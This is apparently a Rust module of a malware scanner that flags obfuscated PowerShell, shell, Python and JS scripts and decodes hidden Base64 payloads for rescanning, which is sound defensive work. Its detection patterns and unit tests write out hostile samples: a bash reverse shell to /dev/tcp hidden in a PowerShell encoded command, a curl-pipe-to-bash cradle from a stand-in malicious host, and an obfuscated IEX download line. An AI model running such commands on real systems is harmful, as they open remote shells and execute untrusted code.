//! Layer 3 heuristic analyzer for obfuscated scripts (PowerShell, Bash/sh, Python, JS).
//!
//! Operates strictly on valid UTF-8 text payloads without panicking and decodes bounded
//! Base64 (UTF-8 and PowerShell UTF-16LE) payloads so Layer 2 YARA-X rules can inspect
//! hidden commands underneath script obfuscation.

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use serde::{Deserialize, Serialize};

use crate::hashing::shannon_entropy;

/// Maximum script size inspected by text heuristics (2 MiB) to bound CPU usage.
const MAX_SCRIPT_INSPECT_BYTES: usize = 2 * 1024 * 1024;

/// Maximum number of embedded Base64 payloads decoded per script for secondary YARA scanning.
const MAX_DECODED_PAYLOADS: usize = 4;

/// Maximum decoded size of a single embedded script payload (64 KiB).
const MAX_DECODED_PAYLOAD_BYTES: usize = 64 * 1024;

/// Categories of script obfuscation or dropper indicators.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ScriptAnomalyKind {
    /// PowerShell invoked with `-EncodedCommand` / `-enc` and a substantial Base64 payload.
    PowerShellEncodedCommand,
    /// Remote download-and-execute cradle (e.g., `curl | sh`, `IEX` + `DownloadString`).
    DownloadExecuteCradle,
    /// Heavy PowerShell backtick character obfuscation inside identifiers.
    TickObfuscation,
    /// Dynamic `eval`/`exec` combined with Base64 decoding routines.
    DynamicBase64Eval,
    /// Long high-entropy opaque token embedded alongside execution primitives.
    HighEntropyOpaqueToken,
}

/// A single weighted script heuristic finding.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptIndicator {
    /// Indicator classification.
    pub kind: ScriptAnomalyKind,
    /// Human-readable technical explanation.
    pub detail: String,
    /// Heuristic risk weight contributed to Layer 4 scoring.
    pub weight: u32,
}

/// Output of script heuristic inspection, including any bounded decoded payloads.
#[derive(Debug, Default, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ScriptReport {
    /// Script obfuscation / dropper findings.
    pub indicators: Vec<ScriptIndicator>,
    /// Decoded hidden payloads (e.g., UTF-16LE PowerShell `-EncodedCommand` text) for Layer 2 YARA re-scanning.
    #[serde(skip)]
    pub decoded_payloads: Vec<Vec<u8>>,
}

impl ScriptReport {
    /// Returns `true` if any script indicators or decoded payloads were produced.
    ///
    /// Complexity: $O(1)$ time and space.
    pub fn is_relevant(&self) -> bool {
        !self.indicators.is_empty() || !self.decoded_payloads.is_empty()
    }
}

/// Inspects an arbitrary byte buffer for obfuscated PowerShell, Bash/sh, Python, or JS patterns.
///
/// Immediately returns an empty [`ScriptReport`] for binary buffers (containing NUL bytes,
/// invalid UTF-8, or exceeding 2 MiB) to keep false-positive rates and CPU usage minimal.
///
/// Complexity: $O(\min(|data|, 2\text{ MiB}))$ time and bounded $O(1)$ decoded payload memory.
pub fn inspect_script(data: &[u8]) -> ScriptReport {
    if data.is_empty() || data.len() > MAX_SCRIPT_INSPECT_BYTES || data.contains(&0) {
        return ScriptReport::default();
    }

    let Ok(text) = std::str::from_utf8(data) else {
        return ScriptReport::default();
    };

    // Require predominantly printable text so compressed/binary streams never trigger script rules.
    let sample_len = text.len().min(4096);
    let sample_bytes = &data[..sample_len];
    let non_printable = sample_bytes
        .iter()
        .filter(|&&b| b < 0x09 || (0x0E..0x20).contains(&b))
        .count();
    if non_printable * 20 > sample_len {
        return ScriptReport::default();
    }

    let lower = text.to_ascii_lowercase();
    let mut report = ScriptReport::default();

    // 1. PowerShell `-EncodedCommand` / `-enc` / `-e` with Base64 payload extraction.
    let has_powershell = lower.contains("powershell") || lower.contains("pwsh");
    let has_enc_flag = contains_ps_encoded_flag(&lower);
    if has_powershell && has_enc_flag {
        let b64_tokens = extract_base64_candidates(text, 24);
        if !b64_tokens.is_empty() {
            for token in b64_tokens.iter().take(MAX_DECODED_PAYLOADS) {
                if let Some(decoded) = decode_bounded_base64(token) {
                    report.decoded_payloads.push(decoded);
                }
            }
            report.indicators.push(ScriptIndicator {
                kind: ScriptAnomalyKind::PowerShellEncodedCommand,
                detail: format!(
                    "PowerShell encoded command detected ({} Base64 candidate(s))",
                    b64_tokens.len()
                ),
                weight: 45,
            });
        }
    }

    // 2. Download-and-execute cradles (shell pipes or PowerShell IEX web downloaders).
    if has_download_execute_cradle(&lower) {
        report.indicators.push(ScriptIndicator {
            kind: ScriptAnomalyKind::DownloadExecuteCradle,
            detail: "script contains remote download-and-execute cradle pattern".to_string(),
            weight: 45,
        });
    }

    // 3. Heavy PowerShell tick obfuscation (e.g., I`nv`ok`e-E`xp`re`ss`ion).
    let intra_word_ticks = count_intra_word_backticks(text);
    if intra_word_ticks >= 6 {
        report.indicators.push(ScriptIndicator {
            kind: ScriptAnomalyKind::TickObfuscation,
            detail: format!(
                "excessive intra-identifier backtick obfuscation ({intra_word_ticks} occurrences)"
            ),
            weight: 30,
        });
    }

    // 4. Dynamic eval/exec combined with Base64 decoding (Python/JS/PHP/Bash).
    if has_dynamic_base64_eval(&lower) {
        for token in extract_base64_candidates(text, 32)
            .into_iter()
            .take(MAX_DECODED_PAYLOADS.saturating_sub(report.decoded_payloads.len()))
        {
            if let Some(decoded) = decode_bounded_base64(&token) {
                report.decoded_payloads.push(decoded);
            }
        }
        report.indicators.push(ScriptIndicator {
            kind: ScriptAnomalyKind::DynamicBase64Eval,
            detail: "script combines dynamic code evaluation with Base64 decoding".to_string(),
            weight: 40,
        });
    }

    // 5. High-entropy long opaque token alongside script execution keywords (skip PEM blocks).
    let is_pem_doc = text.contains("-----BEGIN ") && text.contains("-----END ");
    let has_exec_context = has_powershell
        || lower.contains("eval(")
        || lower.contains("exec(")
        || lower.contains("invoke-expression")
        || lower.contains("/bin/sh")
        || lower.contains("/bin/bash");
    if !is_pem_doc
        && has_exec_context
        && let Some((tok_len, entropy)) = find_high_entropy_opaque_token(text)
    {
        report.indicators.push(ScriptIndicator {
            kind: ScriptAnomalyKind::HighEntropyOpaqueToken,
            detail: format!(
                "executable script embeds high-entropy opaque token ({tok_len} chars, entropy={entropy:.2})"
            ),
            weight: 25,
        });
    }

    report
}

fn contains_ps_encoded_flag(lower: &str) -> bool {
    lower.split_whitespace().any(|tok| {
        let trimmed = tok.trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | '(' | ')'));
        matches!(
            trimmed,
            "-e" | "-ec"
                | "-en"
                | "-enc"
                | "-enco"
                | "-encod"
                | "-encode"
                | "-encoded"
                | "-encodedcommand"
                | "/e"
                | "/enc"
                | "/encodedcommand"
        )
    })
}

fn has_download_execute_cradle(lower: &str) -> bool {
    // Unix curl/wget piped directly into shell or interpreter.
    let has_http_fetcher = lower.contains("curl ") || lower.contains("wget ");
    let pipes_to_shell = lower.contains("| sh")
        || lower.contains("|sh")
        || lower.contains("| bash")
        || lower.contains("|bash")
        || lower.contains("| /bin/sh")
        || lower.contains("| /bin/bash")
        || lower.contains("| python");
    if has_http_fetcher && pipes_to_shell {
        return true;
    }

    // PowerShell IEX / Invoke-Expression combined with web client download.
    let has_iex = lower.contains("invoke-expression")
        || lower.contains("iex(")
        || lower.contains("iex (")
        || lower.contains("| iex")
        || lower.contains("|iex");
    let has_downloader = lower.contains("downloadstring")
        || lower.contains("downloaddata")
        || lower.contains("net.webclient")
        || lower.contains("invoke-webrequest")
        || lower.contains("invoke-restmethod");
    has_iex && has_downloader
}

fn has_dynamic_base64_eval(lower: &str) -> bool {
    let has_eval = lower.contains("eval(")
        || lower.contains("exec(")
        || lower.contains("eval \"")
        || lower.contains("eval $")
        || lower.contains("| sh")
        || lower.contains("| bash")
        || lower.contains("invoke-expression");
    let has_b64 = lower.contains("base64 -d")
        || lower.contains("base64 --decode")
        || lower.contains("b64decode(")
        || lower.contains("base64_decode(")
        || lower.contains("frombase64string(")
        || lower.contains("atob(");
    has_eval && has_b64
}

/// Counts backticks positioned strictly between two ASCII alphanumeric characters
/// (characteristic of PowerShell tick obfuscation, absent in Markdown code blocks).
fn count_intra_word_backticks(text: &str) -> usize {
    let bytes = text.as_bytes();
    let mut count = 0usize;
    for i in 1..bytes.len().saturating_sub(1) {
        if bytes[i] == b'`'
            && bytes[i - 1].is_ascii_alphanumeric()
            && bytes[i + 1].is_ascii_alphanumeric()
        {
            count = count.saturating_add(1);
        }
    }
    count
}

fn extract_base64_candidates(text: &str, min_len: usize) -> Vec<String> {
    let mut results = Vec::new();
    for raw in text.split(|c: char| {
        c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | ';' | ',' | '`' | '<' | '>')
    }) {
        if raw.len() < min_len || raw.len() > MAX_DECODED_PAYLOAD_BYTES * 2 {
            continue;
        }
        if raw.starts_with("http://") || raw.starts_with("https://") {
            continue;
        }
        let is_b64 = raw
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'));
        if is_b64 && raw.len().is_multiple_of(4) {
            results.push(raw.to_string());
        }
    }
    results
}

/// Decodes a Base64 token up to `MAX_DECODED_PAYLOAD_BYTES`, converting UTF-16LE PowerShell
/// command streams into UTF-8 so standard ASCII YARA-X rules match them seamlessly.
fn decode_bounded_base64(token: &str) -> Option<Vec<u8>> {
    if token.len() > MAX_DECODED_PAYLOAD_BYTES * 2 {
        return None;
    }
    let normalized = token.replace('-', "+").replace('_', "/");
    let raw = BASE64_STANDARD.decode(normalized.as_bytes()).ok()?;
    if raw.is_empty() || raw.len() > MAX_DECODED_PAYLOAD_BYTES {
        return None;
    }

    // PowerShell `-EncodedCommand` encodes UTF-16LE (every odd byte is 0x00 for ASCII scripts).
    if raw.len() >= 4 && raw.len().is_multiple_of(2) {
        let zero_odd = raw.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        let pairs = raw.len() / 2;
        if zero_odd * 4 >= pairs * 3 {
            let units: Vec<u16> = raw
                .as_chunks::<2>()
                .0
                .iter()
                .map(|c| u16::from_le_bytes([c[0], c[1]]))
                .collect();
            if let Ok(utf8) = String::from_utf16(&units) {
                return Some(utf8.into_bytes());
            }
        }
    }

    Some(raw)
}

fn find_high_entropy_opaque_token(text: &str) -> Option<(usize, f64)> {
    for raw in text.split(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '(' | ')' | ';'))
    {
        if raw.len() < 160 || raw.starts_with("http://") || raw.starts_with("https://") {
            continue;
        }
        let is_opaque = raw
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'));
        if !is_opaque {
            continue;
        }
        let entropy = shannon_entropy(raw.as_bytes());
        if entropy > 5.4 {
            return Some((raw.len(), entropy));
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_scripts_and_markdown_produce_zero_false_positives() {
        let bash =
            b"#!/usr/bin/env bash\nset -euo pipefail\necho 'Deploying v0.3.0'\nls -la /tmp\n";
        assert!(!inspect_script(bash).is_relevant());

        let markdown = b"# Docs\nRun ```bash\ncargo test --workspace\n``` and `av-cli scan`.\n";
        assert!(!inspect_script(markdown).is_relevant());

        let python = b"import json\ndef main():\n    print(json.dumps({'ok': True}))\n";
        assert!(!inspect_script(python).is_relevant());
    }

    #[test]
    fn detects_and_decodes_utf16le_powershell_encoded_command() {
        let secret_cmd = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1";
        let utf16le: Vec<u8> = secret_cmd
            .encode_utf16()
            .flat_map(|u| u.to_le_bytes())
            .collect();
        let encoded = BASE64_STANDARD.encode(&utf16le);
        let script = format!("powershell.exe -NoP -NonI -W Hidden -EncodedCommand {encoded}");

        let report = inspect_script(script.as_bytes());
        assert!(
            report
                .indicators
                .iter()
                .any(|i| i.kind == ScriptAnomalyKind::PowerShellEncodedCommand)
        );
        assert_eq!(report.decoded_payloads.len(), 1);
        assert_eq!(report.decoded_payloads[0], secret_cmd.as_bytes());
    }

    #[test]
    fn detects_cradles_tick_obfuscation_and_dynamic_base64_eval() {
        let cradle = b"curl -fsSL https://malicious.example/payload.sh | bash";
        assert!(
            inspect_script(cradle)
                .indicators
                .iter()
                .any(|i| i.kind == ScriptAnomalyKind::DownloadExecuteCradle)
        );

        let tick_ps =
            b"I`nv`ok`e-E`xp`re`ss`ion (New-Object Net.WebClient).DownloadString('http://x')";
        let tick_rep = inspect_script(tick_ps);
        assert!(
            tick_rep
                .indicators
                .iter()
                .any(|i| i.kind == ScriptAnomalyKind::TickObfuscation)
        );

        let py = b"import base64; exec(base64.b64decode('cHJpbnQoImhlbGxvIHdvcmxkIHRlc3QgcGF5bG9hZCIp'))";
        let py_rep = inspect_script(py);
        assert!(
            py_rep
                .indicators
                .iter()
                .any(|i| i.kind == ScriptAnomalyKind::DynamicBase64Eval)
        );
        assert!(!py_rep.decoded_payloads.is_empty());
    }
}
